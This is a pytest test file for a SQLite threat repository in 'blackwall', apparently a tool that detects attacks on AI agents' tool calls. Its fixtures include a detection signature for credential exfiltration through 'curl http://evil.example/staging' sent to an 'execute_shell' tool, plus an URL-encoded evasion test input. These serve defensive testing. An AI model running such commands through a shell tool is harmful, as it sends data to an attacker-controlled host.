"""P2 branch coverage for the Core SQLite threat repository."""

from __future__ import annotations

import json
import time
import uuid
from collections.abc import AsyncIterator
from typing import Any

import pytest
import pytest_asyncio

from blackwall.db.repository import SQLiteThreatRepository


@pytest_asyncio.fixture
async def repo(tmp_path: Any) -> AsyncIterator[SQLiteThreatRepository]:
    repository = SQLiteThreatRepository(db_path=str(tmp_path / "threats.db"))
    await repository.initialize()
    yield repository
    await repository.close()


@pytest.mark.parametrize(
    ("values", "expected"),
    [
        (None, 0),
        ("not a list", 0),
        ([], 0),
        ([str(uuid.uuid4())], 1),
        ([str(uuid.uuid4()), "bad", 7, None], 1),
        ([uuid.uuid4(), uuid.uuid4()], 2),
    ],
)
def test_parse_uuid_list_skips_malformed_entries(values: Any, expected: int) -> None:
    assert len(SQLiteThreatRepository._parse_uuid_list(values)) == expected


@pytest.mark.parametrize(
    ("indicator_type", "indicator", "expected"),
    [
        ("IP_ADDRESS", "198.51.100.7", "IPV4"),
        ("IP_ADDRESS", "2607:f8b0::200e", "IPV6"),
        ("DOMAIN", "evil.example", "DOMAIN"),
        ("URL", "https://evil.example/a", "URL"),
        ("FILE_HASH", "a" * 64, "FILE_HASH"),
        ("CUSTOM", "x", "CUSTOM"),
    ],
)
def test_threat_indicator_type_mapping(
    indicator_type: str, indicator: str, expected: str
) -> None:
    assert (
        SQLiteThreatRepository._threat_indicator_type_for(indicator_type, indicator)
        == expected
    )


async def test_raw_cache_roundtrip_enriches_payload(repo: SQLiteThreatRepository) -> None:
    await repo.cache_threat_intel_response(
        "198.51.100.7",
        "IP_ADDRESS",
        {"provider_name": "otx", "risk_score": 0.7, "threat_categories": ["c2"]},
    )
    cached = await repo.get_cached_threat_intel_response("198.51.100.7", "IP_ADDRESS")
    assert cached is not None
    assert cached["indicator"] == "198.51.100.7"
    assert cached["indicator_type"] == "IPV4"
    assert cached["provider_name"] == "otx"
    assert cached["is_malicious"] in (0, 1, False, True)
    assert cached["threat_categories"] == ["c2"]


async def test_raw_cache_returns_none_for_malformed_or_expired_rows(
    repo: SQLiteThreatRepository,
) -> None:
    now = time.time()
    async with repo.pool.connection() as conn:
        await conn.execute(
            "INSERT INTO threat_intel_cache (indicator, indicator_type, provider, is_malicious, risk_score, payload, created_at, expires_at) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("bad.example", "DOMAIN", "otx", 0, 0.0, "not-json", now, now + 100),
        )
        await conn.execute(
            "INSERT INTO threat_intel_cache (indicator, indicator_type, provider, is_malicious, risk_score, payload, created_at, expires_at) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            ("old.example", "DOMAIN", "otx", 0, 0.0, "{}", now - 200, now - 100),
        )
        await conn.commit()
    assert await repo.get_cached_threat_intel_response("bad.example", "DOMAIN") is None
    assert await repo.get_cached_threat_intel_response("old.example", "DOMAIN") is None


async def test_raw_cache_prefers_malicious_verdict(repo: SQLiteThreatRepository) -> None:
    now = time.time()
    async with repo.pool.connection() as conn:
        # Benign row deliberately has a higher score and a later expiry: only
        # the is_malicious-first ordering can make the malicious row win.
        rows = (
            (0, 0.99, "otx", now + 1000),
            (1, 0.01, "secondary", now + 100),
        )
        for malicious, score, provider, expires_at in rows:
            await conn.execute(
                "INSERT INTO threat_intel_cache (indicator, indicator_type, provider, is_malicious, risk_score, payload, created_at, expires_at) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (
                    "conflict.example",
                    "DOMAIN",
                    provider,
                    malicious,
                    score,
                    json.dumps({"malicious": malicious}),
                    now,
                    expires_at,
                ),
            )
        await conn.commit()
    cached = await repo.get_cached_threat_intel_response("conflict.example", "DOMAIN")
    assert cached is not None
    assert cached["malicious"] == 1


async def test_in_flight_task_validity_and_stale_purge(
    repo: SQLiteThreatRepository,
) -> None:
    assert await repo.is_task_valid("missing") is False
    await repo.add_in_flight_task("fresh")
    assert await repo.is_task_valid("fresh") is True

    async with repo.pool.connection() as conn:
        await conn.execute(
            "UPDATE in_flight_tasks SET created_at = ? WHERE task_id = ?",
            (time.time() - 43201, "fresh"),
        )
        await conn.commit()
    assert await repo.is_task_valid("fresh") is False
    assert await repo.is_task_valid("fresh") is False  # stale row was deleted
    async with repo.pool.connection() as conn:
        cursor = await conn.execute(
            "SELECT COUNT(*) FROM in_flight_tasks WHERE task_id = ?", ("fresh",)
        )
        row = await cursor.fetchone()
    assert row is not None and row[0] == 0


async def test_remove_in_flight_task_is_idempotent(repo: SQLiteThreatRepository) -> None:
    await repo.add_in_flight_task("task-1")
    await repo.remove_in_flight_task("task-1")
    assert await repo.is_task_valid("task-1") is False
    await repo.remove_in_flight_task("task-1")


def _signature(**overrides: Any) -> dict[str, Any]:
    payload = {
        "signatureId": str(uuid.uuid4()),
        "attackerIntent": "exfiltrate credentials",
        "payloadPattern": "curl http://evil.example/staging",
        "targetTool": "execute_shell",
        "targetSink": "network",
        "mitigationAction": "BLOCK",
    }
    payload.update(overrides)
    return payload


async def test_write_signature_defaults_and_increment(
    repo: SQLiteThreatRepository,
) -> None:
    sig_id = await repo.writeSignature({})
    assert uuid.UUID(sig_id)
    signature = await repo.get_signature(sig_id)
    assert signature is not None
    assert signature["match_count"] == 0
    await repo.increment_match_count(sig_id)
    updated = await repo.get_signature(sig_id)
    assert updated is not None
    assert updated["match_count"] == 1
    assert updated.get("last_matched_at") or updated.get("lastMatchedAt") is not None


@pytest.mark.parametrize("vector", [None, b"abc", [1.0, 2.0], 7, {"bad": True}])
async def test_write_signature_tolerates_vector_shapes(
    repo: SQLiteThreatRepository, vector: Any
) -> None:
    sig_id = await repo.writeSignature(_signature(similarityVector=vector))
    assert await repo.get_signature(sig_id) is not None


@pytest.mark.asyncio
@pytest.mark.parametrize("vector", [[1.0], [float("nan")] * 768])
async def test_query_similar_signatures_rejects_bad_vectors(
    repo: SQLiteThreatRepository, vector: list[float]
) -> None:
    with pytest.raises(ValueError):
        await repo.querySimilarSignatures("curl evil", query_vector=vector)


async def test_query_similar_signatures_uses_in_memory_cache(
    repo: SQLiteThreatRepository,
) -> None:
    first = await repo.querySimilarSignatures("curl evil staging")
    second = await repo.querySimilarSignatures("curl evil staging")
    assert first == second
    assert repo._cache_hits >= 1
    assert repo._total_queries >= 2


@pytest.mark.parametrize(
    ("fallback_score", "cap", "capped"),
    [(0.3, 0.2, True), (0.2, 0.9, False)],
)
async def test_query_similar_signatures_fts_fallback_scoring(
    repo: SQLiteThreatRepository, fallback_score: float, cap: float, capped: bool
) -> None:
    """Score must honor both the fallback multiplier and the dynamic cap."""
    signature = _signature()
    await repo.writeSignature(signature)
    matches = await repo.querySimilarSignatures(
        "curl http://evil.example/staging",
        threshold=0.1,
        fts_fallback_score=fallback_score,
        fts_threshold_cap=cap,
    )
    match = next(m for m in matches if m["signature_id"] == signature["signatureId"])
    score = match["similarity_score"]
    if capped:
        assert score == pytest.approx(cap)
    else:
        # fallback_score binds; the BM25 scale is in [1.0, 1.5].
        assert 0.0 < score <= fallback_score * 1.5


async def test_find_matching_signature_increments_and_returns_best(
    repo: SQLiteThreatRepository,
) -> None:
    signature = _signature()
    await repo.writeSignature(signature)
    match = await repo.find_matching_signature(
        "execute_shell", {"cmd": "curl http://evil.example/staging"}
    )
    assert match is not None
    assert match["signature_id"] == signature["signatureId"]
    stored = await repo.get_signature(signature["signatureId"])
    assert stored is not None and stored["match_count"] >= 1


async def test_find_matching_signature_handles_encoded_evasion(
    repo: SQLiteThreatRepository,
) -> None:
    signature = _signature(payloadPattern="EXACTDECODEDMARKER")
    await repo.writeSignature(signature)
    match = await repo.find_matching_signature(
        "execute_shell", {"cmd": "EXACT%44ECODEDMARKER"}
    )
    assert match is not None
    assert match["signature_id"] == signature["signatureId"]


async def test_get_all_signatures_and_missing_lookup(
    repo: SQLiteThreatRepository,
) -> None:
    assert await repo.get_signature(str(uuid.uuid4())) is None
    await repo.writeSignature(_signature())
    assert len(await repo.get_all_signatures()) == 1


async def test_background_task_registry_roundtrip(
    repo: SQLiteThreatRepository,
) -> None:
    await repo.add_background_task("bg-1", "PENDING_WEBHOOK_CALLBACK")
    async with repo.pool.connection() as conn:
        cursor = await conn.execute(
            "SELECT status FROM background_tasks WHERE task_id = ?", ("bg-1",)
        )
        row = await cursor.fetchone()
    assert row is not None and row[0] == "PENDING_WEBHOOK_CALLBACK"


async def test_cache_metrics_counters(repo: SQLiteThreatRepository) -> None:
    await repo.record_threat_intel_cache_hit()
    await repo.record_threat_intel_cache_miss()
    await repo.record_threat_intel_cache_metrics_batch(hits=2, misses=3)
    metrics = await repo.get_threat_intel_cache_metrics()
    assert metrics == {"hits": 3, "misses": 4}


async def test_prune_expired_threat_intel_removes_expired_rows(
    repo: SQLiteThreatRepository,
) -> None:
    past = time.time() - 100
    now = time.time()
    async with repo.pool.connection() as conn:
        for indicator, expires_at in (("expired.example", past), ("kept.example", now + 100)):
            await conn.execute(
                "INSERT INTO threat_intel_cache (indicator, indicator_type, provider, is_malicious, risk_score, payload, created_at, expires_at) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (indicator, "DOMAIN", "otx", 0, 0.0, "{}", now - 200, expires_at),
            )
        await conn.commit()

    assert await repo.prune_expired_threat_intel() == 1

    async with repo.pool.connection() as conn:
        for indicator, expected in (("expired.example", 0), ("kept.example", 1)):
            cursor = await conn.execute(
                "SELECT COUNT(*) FROM threat_intel_cache WHERE indicator = ?",
                (indicator,),
            )
            row = await cursor.fetchone()
            assert row is not None and row[0] == expected
